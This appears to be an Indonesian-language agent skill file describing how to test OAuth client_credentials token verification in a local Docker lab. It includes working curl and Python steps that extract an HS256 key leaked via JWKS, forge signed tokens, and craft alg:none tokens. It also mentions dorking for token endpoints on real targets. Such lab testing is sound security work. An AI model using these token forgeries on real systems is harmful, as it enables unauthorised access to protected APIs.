---
name: hx-oauth-token-flow-uji
description: 'Use when uji alur token bearer OAuth: exp, JWKS, alg:none.'
version: 1.1.0
author: kurasi-hermes
license: MIT
category: security
tags: ["oauth", "client-credentials", "jwks", "bearer", "exp", "jwt"]
triggers: ["uji oauth client_credentials", "token exp masih diterima", "JWKS discovery", "bearer token test"]
dependencies: ["docker", "curl", "python3", "node:20-alpine"]
metadata:
  hermes:
    category: security
    tags: [oauth, client-credentials, jwks, bearer, exp, jwt]
    related_skills: [hx-poc-jwt-bypass, hx-graphql-introspection]
---

# Uji alur token OAuth — terbit, pakai, kedaluwarsa, JWKS, alg:none

Alur `client_credentials` adalah pintu paling umum ke API internal: satu `POST` ke `/oauth/token` menukar
kredensial klien jadi bearer token, lalu `/protected` menerima token itu. Yang menentukan temuan bukan
tokennya bisa didapat, melainkan **bagaimana verifier memperlakukan `exp`, `alg`, dan kunci**.

Skill ini menjalankan seluruh siklus di lab sendiri supaya keempat titik uji terbukti hitam-putih:
token sah `200` → token sama setelah `exp` lewat `401` → tanpa token `401` → token `alg:none` palsu `200`.
Pola verifier lemah yang ditiru (dan sering ada di produksi): `alg` dibaca dari **header token**, bukan
dari konfigurasi server, sehingga penyerang memilih algoritma — termasuk `none`.

Lingkungan: Docker lokal `node:20-alpine`, Express 4.19.2 + jsonwebtoken 8.5.1, `127.0.0.1:8885`.
Tanpa akun, tanpa dana, tanpa rate limit eksternal (hanya `sleep` untuk uji kedaluwarsa).

## When to use

- Menemukan `POST /oauth/token` (dork `inurl:/oauth/token`) dengan `grant_type=client_credentials`.
- Ada `/.well-known/jwks.json` atau `/.well-known/oauth-authorization-server` yang bisa dibaca publik.
- Endpoint terlindungi membalas `401`/`403` atas bearer token dan perlu dibuktikan apakah `exp`/`alg` diuji.
- Perlu bukti terstruktur untuk laporan: token kedaluwarsa masih diterima, kunci HS256 terbaca dari JWKS,
  atau `alg:none` diterima tanpa tanda tangan.
- Melatih ulang alur ini sebelum menghadapi target nyata (lab reproducible, 2 menit bangun).

Bukan untuk: refresh token/`authorization_code`+PKCE (alur lain), JWT `kid` traversal, atau RS256→HS256
confusion dengan kunci publik sebagai HMAC (skill `hx-poc-jwt-bypass`).

## Prasyarat

- Docker; image `node:20-alpine` (sudah tersedia lokal, tanpa tarikan registry).
- `curl`, `python3` (base64url + HMAC; `jq` tidak wajib).
- Lab `oauthlab` di `~/.hermes/labs/oauth-lab`, port `8885` — berkas lengkap di
  `references/lab-oauthlab.md`. Port unik per lane, jangan pakai 8884 (lane JWT).
- Kredensial lab: `client_id=lab-client`, `client_secret=lab-secret` (bukan rahasia produksi).

## Prosedur

1. Bangun lab, pastikan hidup, lalu rekam metadata yang memang terbuka.
```bash
cd ~/.hermes/labs/oauth-lab
docker build -t oauth-lab:1 .
docker run -d --name oauthlab -p 8885:8885 oauth-lab:1
sleep 2
T=http://127.0.0.1:8885
curl -s $T/health; echo
curl -s $T/.well-known/oauth-authorization-server
curl -s $T/.well-known/jwks.json
```
2. Baseline negatif: tanpa token harus `401` (kalau `200`, endpoint-nya bukan terlindungi).
```bash
curl -s -o /dev/null -w 'no-token=%{http_code}\n' $T/protected
```
3. Terbitkan token lewat `client_credentials`, simpan ke berkas — jangan hanya ke variabel shell.
```bash
curl -s -X POST $T/oauth/token \
  -d 'grant_type=client_credentials&client_id=lab-client&client_secret=lab-secret' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])' > /tmp/lab.tok
cat /tmp/lab.tok
```
Perhatikan `expires_in` di respons; lab ini `5` detik.
4. Pakai token **segera** dan catat `200` + isi body.
```bash
curl -s -w ' [%{http_code}]\n' $T/protected -H "Authorization: Bearer $(cat /tmp/lab.tok)"
```
5. Tunggu melewati `exp` (`expires_in + 1`), ulangi token yang sama; harus `401 token_expired`.
```bash
sleep 6
curl -s -w ' [%{http_code}]\n' $T/protected -H "Authorization: Bearer $(cat /tmp/lab.tok)"
```
`200` di sini berarti `exp` tidak diuji (temuan: token abadi).
6. Ambil kunci HS256 dari JWKS — `kty:"oct"` dengan `k` base64url adalah rahasia simetris yang bocor.
```bash
curl -s $T/.well-known/jwks.json \
  | python3 -c 'import sys,json,base64;d=json.load(sys.stdin);k=[x for x in d["keys"] if x["kty"]=="oct"][0]["k"];print(base64.urlsafe_b64decode(k+"="*(-len(k)%4)).decode())'
```
7. Tandatangani ulang klaim sendiri dengan kunci itu (sub `penyusup`, `exp` +600) lalu tembak — harus
   `200`. Ini memisahkan "kunci bocor" dari "tanda tangan diabaikan".
```bash
python3 - <<'PY' > /tmp/palsu.tok
import base64,hashlib,hmac,json,time
b=lambda o: base64.urlsafe_b64encode(json.dumps(o,separators=(',',':')).encode()).rstrip(b'=').decode()
h=b({"alg":"HS256","typ":"JWT"}); p=b({"sub":"penyusup","scope":"read:data","exp":int(time.time())+600})
s=base64.urlsafe_b64encode(hmac.new(b"secret123",f"{h}.{p}".encode(),hashlib.sha256).digest()).rstrip(b'=').decode()
print(f"{h}.{p}.{s}")
PY
curl -s -w ' [%{http_code}]\n' $T/protected -H "Authorization: Bearer $(cat /tmp/palsu.tok)"
```
8. Buat token `alg:none` — tiga bagian, tanda tangan kosong (titik penutup wajib) — lalu tembak.
```bash
python3 - <<'PY' > /tmp/none.tok
import base64,json,time
b=lambda o: base64.urlsafe_b64encode(json.dumps(o,separators=(',',':')).encode()).rstrip(b'=').decode()
print(b({"alg":"none","typ":"JWT"})+"."+b({"sub":"penyusup","scope":"read:data","exp":int(time.time())+600})+".")
PY
cut -c1-24 /tmp/none.tok; echo
curl -s -w ' [%{http_code}]\n' $T/protected -H "Authorization: Bearer $(cat /tmp/none.tok)"
```
`200` + `via:"alg:none"` = verifier mempercayai header. `401` juga sah — catat sebagai penolakan,
jangan diakali dengan mengubah server.
9. Jalankan kontrol negatif supaya tiap klaim punya pembanding: `alg:none` dengan `exp` lampau harus
   `401` (membuktikan `exp` tetap diuji di jalur none), dan HS256 bertanda tangan `secret124` harus `401`.
```bash
curl -s -w ' [%{http_code}]\n' $T/protected -H "Authorization: Bearer $(python3 - <<'PY'
import base64,json,time
b=lambda o: base64.urlsafe_b64encode(json.dumps(o,separators=(',',':')).encode()).rstrip(b'=').decode()
print(b({"alg":"none","typ":"JWT"})+"."+b({"sub":"penyusup","exp":int(time.time())-600})+".")
PY
)"
```
10. Simpan seluruh keluaran berurutan ke `bukti.log` (lihat `bukti.sh` di lab), lalu matikan kontainer.
```bash
docker rm -f oauthlab
docker ps -a --filter name=oauthlab --format '{{.Names}} {{.Status}}'   # harus kosong
```

## Kriteria bukti

- Empat baris wajib berurutan: `no-token=401` → token sah `[200]` → token sama setelah `exp` `[401]`
  → `alg:none` `[200]` (atau `[401]` dengan catatan penolakan).
- Token `alg:none` punya tiga bagian dan bagian ketiga kosong; `sub` di body respons = `penyusup`,
  bukan `lab-client` (membuktikan body palsu yang dipakai).
- Kunci HS256 berasal dari JWKS (`k` base64url → `secret123`), bukan dari berkas lab yang dibaca langsung.
- Minimal dua kontrol negatif `401`: `exp` lampau pada `alg:none`, dan tanda tangan kunci salah.
- `bukti.log` berisi perintah dan respons asli berurutan; `verification.md` menempel 3 baris tanpa diedit.

## Jebakan

- `exp` 5 detik sangat pendek: menyiapkan token lalu membaca dokumentasi bisa membuat token mati sebelum
  ditembak. Terbitkan tepat sebelum langkah 4, atau naikkan `TTL`.
- `sleep` diukur dari `exp`, bukan dari awal skrip; `sleep 3` pada TTL 5 kadang masih lolos.
- `alg` case-sensitive di jalur verifikasi nyata (`none` ≠ `None`); lab ini membandingkan lowercase,
  jadi uji varian kapital hanya bila target asli menolak `none`.
- Base64url tanpa padding: pakai `urlsafe_b64encode` + `rstrip(b'=')`. `b64encode` biasa menghasilkan
  `+`/`/` dan token ditolak sebagai malformed.
- `jsonwebtoken` 8.x menerima `none` hanya kalau `algorithms` memuatnya; 9.x lebih ketat. Jangan
  menyimpulkan "library aman" dari versi — lihat bagaimana kode memilih `algorithms`.
- Token tanpa bagian ketiga (`h.p`) membuat `split('.')` panjang 2 → `401 malformed_token`.
- `client_secret_post` mengirim rahasia di body; sebagian server hanya menerima Basic auth. Cek
  `token_endpoint_auth_methods_supported` sebelum menyalahkan kredensial.
- JWKS `oct` sering diabaikan klien yang hanya mendukung RSA — `kid` `lab-hs` sengaja dipisah dari `lab-2026`.
- Jangan menjalankan `docker rm -f` sebelum `bukti.log` tersimpan; kontainer tanpa volume = bukti hilang.
- RFC 6749 §4.4 mendefinisikan `client_credentials`; OIDC Discovery mempublikasikan endpoint di `/.well-known/openid-configuration` (termasuk `jwks_uri`).

## Verifikasi

- Ulangi langkah 3–5 dua kali; urutan `200` lalu `401` harus konsisten, bukan kebetulan waktu.
- Kontrol negatif `alg:none` + `exp` lampau → `401 token_expired` (membuktikan `exp` tidak dilewati
  bersama tanda tangan).
- Kontrol negatif tanda tangan `secret124` → `401 invalid signature` (membuktikan HS256 benar-benar diuji).
- Kontrol positif balik: HS256 sah bertanda tangan kunci dari JWKS → `200`, memisahkan klaim kunci bocor
  dari klaim `alg:none`.
- Cocokkan `sub` pada respons `alg:none` = `penyusup`; bila masih `lab-client`, yang terkirim token lama.
- Tempel 3 baris asli ke `verification.md` dan pastikan `docker ps -a` bersih setelah selesai.

## Rujukan

- `references/lab-oauthlab.md` — Dockerfile, `app.js` (verifier lemah), `bukti.sh`, pembersihan.
- `references/dorks.md` — pencarian endpoint token/JWKS di target nyata (≤25 baris).
- `verification.md` — keluaran asli 2026-12-19T22:07:49Z termasuk tiga kontrol negatif.
- `provenance.md` — RFC 6749/7515/7517, GHSA-c7hr-j4mj-j2w6, sha256 sumber, lisensi, apa yang diubah.

## Sumber diperiksa

- `https://www.rfc-editor.org/rfc/rfc6749.html` — RFC 6749: OAuth 2.0 Authorization Framework, termasuk client credentials (dibuka 2026-12-21).
- `https://openid.net/specs/openid-connect-discovery-1_0.html` — OIDC Discovery: dokumen metadata di `/.well-known/openid-configuration` (issuer, jwks_uri, endpoint) (dibuka 2026-12-21).
